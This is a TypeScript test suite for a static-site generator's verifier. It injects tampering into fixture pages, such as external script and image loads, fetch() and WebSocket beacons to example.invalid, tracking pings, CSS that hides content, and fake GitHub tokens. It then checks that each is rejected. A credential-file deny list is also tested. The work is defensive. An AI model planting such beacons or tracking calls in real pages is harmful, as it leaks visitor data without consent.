      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 7: external protocol-relative <script> load',
    expectedFailedCheck: 7,
    mutate: (dir) => {
      const p = path.join(dir, 'orrery', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace('</body>', '<script src="//example.invalid/lib.js"></script></body>');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 7: external url(...) in assets/style.css',
    expectedFailedCheck: 7,
    mutate: (dir) => {
      const p = path.join(dir, 'assets', 'style.css');
      fs.appendFileSync(p, '\nbody { background-image: url("https://example.invalid/bg.png"); }\n');
    },
  },
  {
    name: 'check 7: non-void <style/> self-closing bypass attempt',
    expectedFailedCheck: 7,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace('</head>', '<style/>body{background:url("https://example.invalid/x.png")}</style></head>');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 7: CSS string containing /* cannot hide subsequent url(...)',
    expectedFailedCheck: 7,
    mutate: (dir) => {
      const p = path.join(dir, 'assets', 'style.css');
      fs.appendFileSync(p, '\nbody::before { content: "a/*b"; background: url("https://example.invalid/c.png"); } /* end */\n');
    },
  },
  {
    name: 'check 7: specialist-local CSS with image-set external URL',
    expectedFailedCheck: 7,
    mutate: (dir) => {
      writeFileAtomic(path.join(dir, 'polaris', 'local.css'), 'div { background-image: image-set("https://example.invalid/a.png" 1x); }\n');
    },
  },
  {
    name: 'check 7: iframe srcdoc and imagesrcset network load',
    expectedFailedCheck: 7,
    mutate: (dir) => {
      const p = path.join(dir, 'orrery', 'index.html');
      const html = fs.readFileSync(p, 'utf8')
        .replace('</head>', '<link rel="preload" as="image" imagesrcset="https://example.invalid/i.png 1x"></head>')
        .replace('</main>', '<iframe srcdoc="<img src=&quot;https://example.invalid/p.png&quot;>"></iframe></main>');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 7: specialist SVG with external <feImage href>',
    expectedFailedCheck: 7,
    mutate: (dir) => {
      writeFileAtomic(path.join(dir, 'orrery', 'diagram.svg'), '<svg xmlns="http://www.w3.org/2000/svg"><filter><feImage href="https://example.invalid/x.png"/></filter></svg>');
    },
  },
  {
    name: 'check 1: stale HTML missing updated capture.capturedAt timestamp',
    expectedFailedCheck: 1,
    mutate: (dir) => {
      const p = path.join(dir, 'data', 'capture.json');
      const data = JSON.parse(fs.readFileSync(p, 'utf8')) as Record<string, unknown>;
      data['capturedAt'] = '2026-12-26T11:30:00Z';
      writeJsonAtomic(p, data);
    },
  },
  {
    name: 'check 3: cross-surface <li data-link> points to wrong counterpart page',
    expectedFailedCheck: 3,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '<li data-link="part:packages/core realizes goal:reliable-delivery">Realized by <a href="../orrery/index.html#part:packages/core">part:packages/core</a> <span class="label observed">observed</span></li>',
        '<li data-link="part:packages/core realizes goal:reliable-delivery">Realized by <a href="../index.html#main-content">wrong</a> <span class="label observed">observed</span></li>',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 4: entity element hidden via [hidden] attribute',
    expectedFailedCheck: 4,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '<article class="entity" id="goal:fast-recovery">',
        '<article class="entity" id="goal:fast-recovery" hidden>',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 4: entity element hidden via inline display:none style',
    expectedFailedCheck: 4,
    mutate: (dir) => {
      const p = path.join(dir, 'orrery', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '<article class="entity" id="part:docs">',
        '<article class="entity" id="part:docs" style="display: none">',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 5: observed entity cites only an absent source (unread-source rejection)',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'data', 'polaris.json');
      const data = JSON.parse(fs.readFileSync(p, 'utf8')) as SurfaceRecord;
      writeJsonAtomic(p, {
        ...data,
        entities: data.entities.map((e) => (e.id === 'goal:purpose' ? { ...e, sources: ['roadmap#L1'] } : e)),
      });
    },
  },
  {
    name: 'check 5: HTML entity label class mismatches data record label',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        /(<article class="entity" id="goal:fast-recovery">[\s\S]*?)<span class="label inferred">inferred<\/span>/u,
        '$1<span class="label observed">observed</span>',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 6: visible .gap-stat text tampered while data-count/data-total kept intact',
    expectedFailedCheck: 6,
    mutate: (dir) => {
      const p = path.join(dir, 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        /(data-gap="goals-without-parts" data-count="1" data-total="2"[\s\S]*?<p class="gap-stat">)1 \/ 2/u,
        '$10 / 2',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 7: inline <script> fetch() call forbidden',
    expectedFailedCheck: 7,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '</body>',
        '<script>fetch("https://example.invalid/api");</script></body>',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 7: standalone .js file with network call under site root',
    expectedFailedCheck: 7,
    mutate: (dir) => {
      writeFileAtomic(path.join(dir, 'orrery', 'widget.js'), 'const ws = new WebSocket("wss://example.invalid/s"); void ws;\n');
    },
  },
  {
    name: 'check 7: supplemental .html file with external image load',
    expectedFailedCheck: 7,
    mutate: (dir) => {
      writeFileAtomic(
        path.join(dir, 'polaris', 'supplement.html'),
        '<!doctype html><html lang="en"><body><img src="https://example.invalid/p.png"></body></html>\n',
      );
    },
  },
  {
    name: 'check 7: multi-URL ping attribute with external URL after local URL',
    expectedFailedCheck: 7,
    mutate: (dir) => {
      const p = path.join(dir, 'orrery', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '</main>',
        '<p><a href="index.html" ping="local.txt https://example.invalid/track">click</a></p></main>',
      );
      writeFileAtomic(p, html);
    },
  },
  // ASR Round 2 verifier hardening mutations (Codex E3/E20/E21)
  {
    name: 'check 1: comment-only capturedAt inside header cannot satisfy freshness',
    expectedFailedCheck: 1,
    mutate: (dir) => {
      const capPath = path.join(dir, 'data', 'capture.json');
      const cap = JSON.parse(fs.readFileSync(capPath, 'utf8')) as Record<string, unknown>;
      cap['capturedAt'] = '2026-12-26T14:00:00Z';
      writeJsonAtomic(capPath, cap);
      for (const rel of ['index.html', 'polaris/index.html', 'orrery/index.html', 'trajectory/index.html'] as const) {
        const p = path.join(dir, rel);
        const html = fs.readFileSync(p, 'utf8').replace(
          '<header class="site-header-meta">',
          '<header class="site-header-meta"><!-- 2026-12-26T14:00:00Z -->',
        );
        writeFileAtomic(p, html);
      }
    },
  },
  {
    name: 'check 4: entity placed inside <template> element',
    expectedFailedCheck: 4,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '<article class="entity" id="goal:fast-recovery">',
        '<template><article class="entity" id="goal:fast-recovery">',
      ).replace('</main>', '</template></main>');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 4: <style> rule hiding specific entity #<id> with display:none',
    expectedFailedCheck: 4,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '</head>',
        '<style>#goal\\:fast-recovery { display: none; }</style></head>',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 4: <style> rule hiding .entity class with visibility:hidden',
    expectedFailedCheck: 4,
    mutate: (dir) => {
      const p = path.join(dir, 'orrery', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '</head>',
        '<style>article.entity { visibility: hidden; }</style></head>',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 5: contaminated capture.json containing secret triggers SEC-5 failure',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const capPath = path.join(dir, 'data', 'capture.json');
      const cap = JSON.parse(fs.readFileSync(capPath, 'utf8')) as CaptureRecord;
      writeJsonAtomic(capPath, {
        ...cap,
        madeBy: { tool: 'ghp_1234567890abcdefghij1234567890', provider: 'none' },
      });
    },
  },
  {
    name: 'check 5: contaminated polaris.json entity containing secret triggers SEC-5 failure',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'data', 'polaris.json');
      const data = JSON.parse(fs.readFileSync(p, 'utf8')) as SurfaceRecord;
      writeJsonAtomic(p, {
        ...data,
        unknowns: [...data.unknowns, { question: 'Leak', reason: 'token=ghp_1234567890abcdefghij1234567890' }],
      });
    },
  },
  {
    name: 'check 5: rendered [data-headline] text mismatches data record headline.text',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        'Deliver messages reliably with zero network leaks.',
        'Tampered different headline text.',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 5: rendered <li data-link> label span mismatches owning data link label',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '<li data-link="work:gh/1 serves goal:reliable-delivery">Served by <a href="../trajectory/index.html#work:gh/1">work:gh/1</a> <span class="label inferred">inferred</span></li>',
        '<li data-link="work:gh/1 serves goal:reliable-delivery">Served by <a href="../trajectory/index.html#work:gh/1">work:gh/1</a> <span class="label observed">observed</span></li>',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 6: hidden .gap-stat element inside [data-gap] card',
    expectedFailedCheck: 6,
    mutate: (dir) => {
      const p = path.join(dir, 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '<p class="gap-stat">1 / 2',
        '<p class="gap-stat" style="display: none">1 / 2',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 6: [data-gap] card hidden via [hidden] attribute',
    expectedFailedCheck: 6,
    mutate: (dir) => {
      const p = path.join(dir, 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '<article class="gap-card" data-gap="goals-without-parts"',
        '<article class="gap-card" hidden data-gap="goals-without-parts"',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 7: inline onload event handler calling fetch()',
    expectedFailedCheck: 7,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '<body>',
        '<body onload="fetch(\'https://example.invalid/ping\')">',
      );
      writeFileAtomic(p, html);
    },
  },
  // ASR Round 3 Stage 3A verifier hardening mutations (Codex E6, E16, E17, E18, E19)
  {
    name: 'check 1: captureId mismatch between capture.json and polaris.json',
    expectedFailedCheck: 1,
    mutate: (dir) => {
      const capPath = path.join(dir, 'data', 'capture.json');
      const cap = JSON.parse(fs.readFileSync(capPath, 'utf8')) as CaptureRecord;
      writeJsonAtomic(capPath, { ...cap, captureId: 'gen-000000000002' });
    },
  },
  {
    name: 'check 3: missing local requires <li data-link> on trajectory page (E17)',
    expectedFailedCheck: 3,
    mutate: (dir) => {
      const p = path.join(dir, 'trajectory', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replaceAll(
        'data-link="work:gh/3 requires work:gh/1"',
        'data-removed="true"',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 3: missing reciprocal local depends-on <li data-link> on orrery page (E17)',
    expectedFailedCheck: 3,
    mutate: (dir) => {
      const p = path.join(dir, 'orrery', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace(
        '<li data-link="part:apps/cli depends-on part:packages/core">Depended on by <a href="#part:apps/cli">part:apps/cli</a> <span class="label observed">observed</span></li>',
        '',
      );
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 4: external assets/style.css type selector hides article elements (E16)',
    expectedFailedCheck: 4,
    mutate: (dir) => {
      fs.appendFileSync(path.join(dir, 'assets', 'style.css'), '\narticle { display: none; }\n');
    },
  },
  {
    name: 'check 4: external assets/style.css combinator selector hides entities via opacity: 0 (E16)',
    expectedFailedCheck: 4,
    mutate: (dir) => {
      fs.appendFileSync(path.join(dir, 'assets', 'style.css'), '\nmain > article.entity { opacity: 0; }\n');
    },
  },
  {
    name: 'check 4: ancestor <main> hidden via clip-path: inset(100%) in external CSS (E16)',
    expectedFailedCheck: 4,
    mutate: (dir) => {
      fs.appendFileSync(path.join(dir, 'assets', 'style.css'), '\nbody main { clip-path: inset(100%); }\n');
    },
  },
  {
    name: 'check 5: [data-headline] hidden via external CSS font-size: 0 (E16)',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      fs.appendFileSync(path.join(dir, 'assets', 'style.css'), '\n[data-headline] { font-size: 0; }\n');
    },
  },
  {
    name: 'check 5: [data-headline] hidden via aria-hidden="true" (E16)',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace('data-headline>', 'data-headline aria-hidden="true">');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 5: secret leaked into polaris/index.html caught by Check 5 without echoing secret (E19)',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'polaris', 'index.html');
      const html = fs.readFileSync(p, 'utf8').replace('</main>', '<p>ghp_HtmlLeakSecretValue1234567890abcd</p></main>');
      writeFileAtomic(p, html);
    },
  },
  {
    name: 'check 5: secret leaked into assets/style.css caught by Check 5 without echoing secret (E19)',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      fs.appendFileSync(path.join(dir, 'assets', 'style.css'), '\n/* ghp_CssLeakSecretValue1234567890abcd */\n');
    },
  },
  {
    name: 'check 5: live external tracker beads with status read missing readAt fails provenance check (E18)',
    expectedFailedCheck: 5,
    mutate: (dir) => {
      const p = path.join(dir, 'data', 'trajectory.json');
      const data = JSON.parse(fs.readFileSync(p, 'utf8')) as SurfaceRecord;
      writeJsonAtomic(p, {
        ...data,
        sources: [{ id: 'beads', locator: 'Beads tracker (bd)', status: 'read' }],
        headline: { ...data.headline, sources: ['beads'] },
        entities: data.entities.map((e) => ({ ...e, sources: ['beads'] })),
        links: data.links.map((l) => ({ ...l, sources: ['beads'] })),
      });
    },
  },
  {
    name: 'check 6: external assets/style.css hides .gap-stat via opacity: 0 (E16)',
    expectedFailedCheck: 6,
    mutate: (dir) => {
      fs.appendFileSync(path.join(dir, 'assets', 'style.css'), '\n.gap-card .gap-stat { opacity: 0; }\n');
    },
  },
];

describe('rule-6 mutation suite for all 7 site-contract checks', () => {
  it.each(MUTATION_CASES)('$name fails check $expectedFailedCheck', ({ expectedFailedCheck, mutate }) => {
    const dir = makeTempDir('syzygy-site-mut-');
    makeValidSiteFixture(dir);
    mutate(dir);
    const report = checkSite(dir);
    expect(report.passed).toBe(false);
    const target = report.checks.find((c) => c.id === expectedFailedCheck)!;
    expect(target.passed).toBe(false);
    expect(target.failures.length).toBeGreaterThan(0);
  });
});

describe('inspectProviders', () => {
  it('requires all 4 surfaces and valid modes, reports entry availability, and fails closed when absent or invalid', () => {
    const root = makeTempDir('syzygy-site-providers-');
    const missing = inspectProviders(root);
    expect(missing.ok).toBe(false);

    writeFileAtomic(path.join(root, 'apps', 'syzygy', 'dist', 'main.js'), '// built entry\n');

    // Missing required surface (polaris) fails closed.
    writeJsonAtomic(path.join(root, '.agents', 'skills', 'syzygy', 'references', 'providers.json'), {
      contract: 1,
      updatedAt: '2026-12-26',
      surfaces: {
        platform: { mode: 'adapter', stages: ['launch', 'join', 'check'], branch: 'main', entry: 'apps/syzygy/dist/main.js', optIn: false },
        orrery: { mode: 'helper', stages: [], branch: 'other', entry: 'apps/orrery-study/missing.mjs', optIn: false },
        trajectory: { mode: 'none', stages: [], branch: null, entry: null, optIn: false },
      },
    });
    expect(inspectProviders(root).ok).toBe(false);

    // Invalid mode fails closed.
    writeJsonAtomic(path.join(root, '.agents', 'skills', 'syzygy', 'references', 'providers.json'), {
      contract: 1,
      updatedAt: '2026-12-26',
      surfaces: {
        platform: { mode: 'bogus-mode', stages: [], branch: 'main', entry: null, optIn: false },
        polaris: { mode: 'adapter', stages: ['record', 'page'], branch: 'main', entry: 'apps/syzygy/dist/main.js', optIn: false },
        orrery: { mode: 'helper', stages: [], branch: 'other', entry: null, optIn: false },
        trajectory: { mode: 'none', stages: [], branch: null, entry: null, optIn: false },
      },
    });
    expect(inspectProviders(root).ok).toBe(false);

    // Complete valid providers.json with all 4 surfaces passes.
    writeJsonAtomic(path.join(root, '.agents', 'skills', 'syzygy', 'references', 'providers.json'), {
      contract: 1,
      updatedAt: '2026-12-26',
      surfaces: {
        platform: { mode: 'adapter', stages: ['launch', 'join', 'check'], branch: 'main', entry: 'apps/syzygy/dist/main.js', optIn: false },
        polaris: { mode: 'adapter', stages: ['record', 'page'], branch: 'main', entry: 'apps/syzygy/dist/main.js', optIn: false },
        orrery: { mode: 'helper', stages: [], branch: 'other', entry: 'apps/orrery-study/missing.mjs', optIn: false },
        trajectory: { mode: 'none', stages: [], branch: null, entry: null, optIn: false },
      },
    });

    const result = inspectProviders(root);
    expect(result.ok).toBe(true);
    if (!result.ok) return;
    expect(result.surfaces.map((s) => [s.surface, s.mode, s.entryAvailable])).toEqual([
      ['platform', 'adapter', true],
      ['polaris', 'adapter', true],
      ['orrery', 'helper', false],
      ['trajectory', 'none', false],
    ]);
  });
});

describe('Stage 1A hardening: containment, contract validation, SEC-5 screening, open-work evidence, and shared page helpers', () => {
  it('handles isWithinPath("..site"), strict encodeContractSegment, ISO capturedAt validation, and coverage.shown <= total', () => {
    expect(isWithinPath('/p', '/p')).toBe(true);
    expect(isWithinPath('/p', '/p/..site')).toBe(true);
    expect(isWithinPath('/p', '/p/..site/file.md')).toBe(true);
    expect(isWithinPath('/p', '/p/..')).toBe(false);
    expect(isWithinPath('/p', '/other')).toBe(false);

    const encoded = encodeContractSegment("goal/a!b'c(d)e*f g");
    expect(encoded).toBe('goal/a%21b%27c%28d%29e%2Af%20g');
    expect(/^[A-Za-z0-9._~/:-]+$/u.test(encoded.replace(/%[0-9A-F]{2}/gu, ''))).toBe(true);

    const baseCapture = {
      contract: 1,
      project: { name: 'demo', path: '/tmp/demo', kind: 'folder' },
      revision: null,
      uncommitted: null,
      behindRemote: null,
      capturedAt: '2026-12-26T10:00:00Z',
      captureId: TEST_CAPTURE_ID,
      madeBy: { tool: 'syzygy', provider: 'none' },
    };
    expect(validateCaptureRecord(baseCapture).ok).toBe(true);
    expect(validateCaptureRecord({ ...baseCapture, capturedAt: '2024-02-29T12:30:00+02:00' }).ok).toBe(true);
    expect(validateCaptureRecord({ ...baseCapture, capturedAt: 'not-a-date' }).ok).toBe(false);
    expect(validateCaptureRecord({ ...baseCapture, capturedAt: '2026-02-30T00:00:00Z' }).ok).toBe(false);
    expect(validateCaptureRecord({ ...baseCapture, capturedAt: '2026-02-29T00:00:00Z' }).ok).toBe(false);
    expect(validateCaptureRecord({ ...baseCapture, capturedAt: '2026-12-26' }).ok).toBe(false);

    const badCoverage = {
      contract: 1,
      surface: 'polaris',
      revision: null,
      captureId: TEST_CAPTURE_ID,
      headline: { text: 'Ok.', label: 'unknown', reason: 'test' },
      sources: [],
      coverage: { shown: 5, total: 2, rule: 'test' },
      entities: [],
      links: [],
      disagreements: [],
      unknowns: [],
    };
    expect(validateSurfaceRecord(badCoverage, 'polaris').ok).toBe(false);
  });

  it('refuses symlink escapes in writeSiteFileAtomic / writeSiteJsonAtomic and bounds readBoundedRegularFile / readBoundedJsonFile without leaking secrets', () => {
    const scratch = makeTempDir('syzygy-site-atomic-');
    const outRoot = path.join(scratch, 'site-out');
    const outside = path.join(scratch, 'outside');
    fs.mkdirSync(outRoot, { recursive: true });
    fs.mkdirSync(outside, { recursive: true });

    // Parent directory symlink escaping outRoot must throw and never write outside.
    fs.symlinkSync(outside, path.join(outRoot, 'data'));
    expect(() => writeSiteJsonAtomic(outRoot, 'data/capture.json', { ok: true })).toThrow(/symbolic link/u);
    expect(fs.existsSync(path.join(outside, 'capture.json'))).toBe(false);

    // Symlink target file escaping outRoot must throw.
    fs.unlinkSync(path.join(outRoot, 'data'));
    fs.mkdirSync(path.join(outRoot, 'data'));
    const outsideTarget = path.join(outside, 'victim.txt');
    writeFileAtomic(outsideTarget, 'original');
    fs.symlinkSync(outsideTarget, path.join(outRoot, 'data', 'evil.txt'));
    expect(() => writeSiteFileAtomic(outRoot, 'data/evil.txt', 'overwritten')).toThrow(/symbolic link/u);
    expect(fs.readFileSync(outsideTarget, 'utf8')).toBe('original');

    // Traversal and absolute paths refused.
    expect(() => writeSiteFileAtomic(outRoot, '../escape.txt', 'bad')).toThrow(/unsafe/u);
    expect(() => writeSiteFileAtomic(outRoot, '/etc/escape.txt', 'bad')).toThrow(/invalid/u);

    // Bounded reader enforces size limit and symlink containment, and never echoes secret fragments from invalid JSON.
    const bigFile = path.join(outRoot, 'big.txt');
    writeSiteFileAtomic(outRoot, 'big.txt', 'a'.repeat(512));
    expect(readBoundedRegularFile(bigFile, 128, outRoot).ok).toBe(false);
    expect(readBoundedRegularFile(path.join(outRoot, 'data', 'evil.txt'), 1024, outRoot).ok).toBe(false);

    const secretToken = 'ghp_1234567890abcdefghij1234567890';
    const badJsonPath = path.join(outRoot, 'bad.json');
    writeSiteFileAtomic(outRoot, 'bad.json', `{"token": "${secretToken}" broken`);
    const badJson = readBoundedJsonFile(badJsonPath, 1024, outRoot);
    expect(badJson.ok).toBe(false);
    if (!badJson.ok) {
      expect(badJson.error).not.toContain(secretToken);
    }
  });

  it('screens secrets fail-closed across screenPublishedText, screenPublishedId, screenDiagnostic, and screenSurfaceRecord', () => {
    const fakeToken = 'ghp_SecretTokenValue1234567890abcd';
    expect(containsSecret(fakeToken)).toBe(true);
    expect(containsSecret('plain safe text')).toBe(false);

    const txt = screenPublishedText(`prefix ${fakeToken} suffix`, '[withheld]');
    expect(txt).toEqual({ text: '[withheld]', withheld: true });

    const idRes = screenPublishedId(`goal:${fakeToken}`, 'goal:');
    expect(idRes.withheld).toBe(true);
    expect(idRes.id).toMatch(/^goal:withheld-[0-9a-f]{8}$/u);
    expect(idRes.id).not.toContain(fakeToken);

    expect(screenDiagnostic(`fatal: token=${fakeToken}`, 'git failed')).toBe('git failed');
    expect(screenDiagnostic('x'.repeat(400), 'too long')).toBe('too long');
    expect(screenDiagnostic('fatal: bad revision', 'fallback')).toBe('fatal: bad revision');

    const dirtyRecord: SurfaceRecord = {
      contract: 1,
      surface: 'polaris',
      revision: REV,
      captureId: TEST_CAPTURE_ID,
      headline: { text: `Use ${fakeToken}`, label: 'observed', sources: ['readme'] },
      sources: [
        { id: 'readme', locator: 'README.md', status: 'read' },
        { id: 'err', locator: 'ERR.md', status: 'unreadable', reason: `password=${fakeToken}` },
      ],
      coverage: {
        shown: 1,
        total: 1,
        rule: 'all',
        leftOut: [{ what: 'secret', why: `token=${fakeToken}` }],
      },
      entities: [
        {
          id: `goal:${fakeToken}`,
          title: `Goal using ${fakeToken}`,
          label: 'observed',
          sources: ['readme'],
          facts: {
            kind: 'outcome',
            standing: 'adopted',
            statement: `https://alice:${fakeToken}@example.invalid/api`,
          },
        },
      ],
      links: [
        {
          from: `goal:${fakeToken}`,
          relation: 'part-of',
          to: `goal:${fakeToken}`,
          label: 'inferred',
          sources: ['readme'],
          why: `Matched ${fakeToken}`,
        },
      ],
      disagreements: [{ text: `Conflict with ${fakeToken}`, sources: ['readme'] }],
      unknowns: [{ question: 'Missing?', reason: `Error ${fakeToken}` }],
    };

    const screened = screenSurfaceRecord(dirtyRecord);
    expect(screened.withheldCount).toBeGreaterThan(0);
    expect(JSON.stringify(screened.record)).not.toContain(fakeToken);
    expect(screened.record.sources).toContainEqual(expect.objectContaining({ id: 'sec5-screening', status: 'withheld' }));
    expect(screened.record.unknowns.some((u) => u.question.includes('SEC-5'))).toBe(true);
    expect(validateSurfaceRecord(screened.record, 'polaris').ok).toBe(true);
  });

  it('keeps open-work gaps unknown when trajectory only read git-log (no tracker), and honors provider:none disclosure + expanded credential paths + folder ..site/skippedDirs + shared page helpers', () => {
    const dir = makeTempDir('syzygy-site-gitlog-only-');
    const fixture = makeValidSiteFixture(dir, {
      capture: {
        contract: SITE_CONTRACT_VERSION,
        project: { name: 'demo-local', path: path.join(path.dirname(dir), `${path.basename(dir)}-proj`), kind: 'git' },
        revision: REV,
        uncommitted: 0,
        behindRemote: 0,
        capturedAt: '2026-12-26T10:00:00Z',
        captureId: TEST_CAPTURE_ID,
        madeBy: { tool: 'syzygy', provider: 'none' },
      },
      trajectory: {
        contract: 1,
        surface: 'trajectory',
        revision: REV,
        captureId: TEST_CAPTURE_ID,
        headline: {
          text: 'No issue tracker was read; showing 1 recent Git commit only.',
          label: 'unknown',
          reason: 'No tracker was read.',
        },
        sources: [
          { id: 'beads', locator: '.beads', status: 'not-attempted', reason: 'Skipped by --no-live-trackers.' },
          { id: 'git-log', locator: 'git log', status: 'read' },
        ],
        coverage: { shown: 1, total: null, rule: 'Git-commit fallback' },
        entities: [
          {
            id: 'work:git/111111111111',
            title: 'Initial commit',
            label: 'observed',
            sources: ['git-log'],
            facts: { state: 'closed' },
          },
        ],
        links: [],
        disagreements: [],
        unknowns: [{ question: 'Open work?', reason: 'No tracker read.' }],
      },
    });

    expect(hasOpenWorkEvidence(fixture.trajectory)).toBe(false);
    const gaps = computeGaps(fixture.polaris, fixture.orrery, fixture.trajectory);
    const gwow = gaps.find((g) => g.key === 'goals-without-open-work')!;
    const owwg = gaps.find((g) => g.key === 'open-work-without-goals')!;
    expect(gwow.count).toBe('unknown');
    expect(gwow.total).toBe(2);
    expect(gwow.unknownReason).toContain('open-work tracker');
    expect(owwg.count).toBe('unknown');
    expect(owwg.total).toBe('unknown');

    const indexHtml = fs.readFileSync(path.join(dir, 'index.html'), 'utf8');
    expect(indexHtml).toContain('Built locally without invoking a model');
    expect(indexHtml).toContain('tabindex="0" role="region"');
    expect(checkSite(dir).passed).toBe(true);

    // Expanded credential path withholding
    for (const denied of [
      '.git-credentials',
      '.authinfo',
      '.envrc',
      'prod.env',
      'infra/prod.tfvars',
      'infra/terraform.tfstate',
      'infra/terraform.tfstate.backup',
      'application_default_credentials.json',
      'client_secret_1234.json',
      '.vault-token',
      '.ssh/config',
      'sub/.gnupg/pubring.kbx',
    ]) {
      expect(isCredentialPath(denied), `${denied} must be withheld`).toBe(true);
    }
    for (const allowed of ['.env.example', '.env.sample', '.env.template', 'docs/security.md']) {
      expect(isCredentialPath(allowed), `${allowed} must be allowed`).toBe(false);
    }

    // Folder walker handles ..site and discloses skippedDirs (.git, node_modules, dist).
    const folder = makeTempDir('syzygy-site-folder-walk-');
    writeFileAtomic(path.join(folder, '..site', 'note.md'), '# Note\n');
    writeFileAtomic(path.join(folder, 'node_modules', 'pkg', 'index.js'), 'export {};\n');
    writeFileAtomic(path.join(folder, 'dist', 'out.js'), 'export {};\n');
    const listed = listFolderFiles(folder);
    expect(listed.ok).toBe(true);
    if (listed.ok) {
      expect(listed.files).toContain('..site/note.md');
      expect(listed.skippedDirs).toEqual(['dist', 'node_modules']);
    }

    // Shared CSS & page-shared helpers
    expect(SITE_STYLE_CSS).toContain('scroll-margin-top: 5.5rem;');
    expect(SITE_STYLE_CSS).toContain('scroll-margin-top: 8.5rem;');
    expect(SITE_STYLE_CSS).toContain('.figure-wrap');
    expect(SITE_STYLE_CSS).toContain('.figure-svg');
    expect(truncateSvgText('hello   world', 8)).toBe('hello w…');
    expect(formatSourceRefDisplay('readme#L1', new Map([['readme', 'README.md']]))).toBe('README.md (readme#L1)');
    expect(renderFigureWrap('<svg></svg>', 'Map')).toContain('tabindex="0" role="region"');
    expect(renderTableWrap('<table></table>', 'Tbl')).toContain('tabindex="0" role="region"');
    expect(renderSourcesSection(fixture.polaris, 'data-polaris-table="sources"')).toContain('data-polaris-table="sources"');
    expect(renderDisagreementsSection({ ...fixture.polaris, disagreements: [{ text: 'Diff', sources: ['readme#L1'] }] })).toContain('README.md (readme#L1)');
    expect(renderUnknownsSection(fixture.polaris)).toContain('<span class="label unknown">unknown</span>');

    const sib = readSiblingSurface(dir, 'trajectory', { revision: REV, captureId: TEST_CAPTURE_ID });
    expect(sib.observed).toBe(false);
    expect(sib.complete).toBe(false);
    expect(sib.openWorkObserved).toBe(false);
    expect(sib.record).not.toBeNull();
  });
});

describe('ASR Round 2 Stage 2A regressions: SEC-5 downgrades, containment, strict open-work evidence, providers, diff, shared helpers', () => {
  it('downgrades entity.label to unknown when screenSurfaceRecord redacts entity.title, screens capture metadata, and sanitizes error outputs/payloads', () => {
    const secret = 'ghp_SecretTokenValue1234567890abcd';
    const record: SurfaceRecord = {
      contract: 1,
      surface: 'polaris',
      revision: REV,
      captureId: TEST_CAPTURE_ID,
      headline: { text: 'Safe headline.', label: 'observed', sources: ['readme'] },
      sources: [{ id: 'readme', locator: 'README.md', status: 'read' }],
      coverage: { shown: 1, total: 1, rule: 'all' },
      entities: [
        {
          id: 'goal:clean-id',
          title: `Use token ${secret}`,
          label: 'observed',
          sources: ['readme'],
          facts: { kind: 'outcome', standing: 'adopted' },
        },
      ],
      links: [],
      disagreements: [],
      unknowns: [],
    };
    const screened = screenSurfaceRecord(record);
    expect(screened.withheldCount).toBeGreaterThan(0);
    const entity = screened.record.entities[0]!;
    expect(entity.title).toBe('Withheld item (SEC-5)');
    expect(entity.label).toBe('unknown');
    expect(entity.reason).toBe('Title withheld by SEC-5 secret screening.');
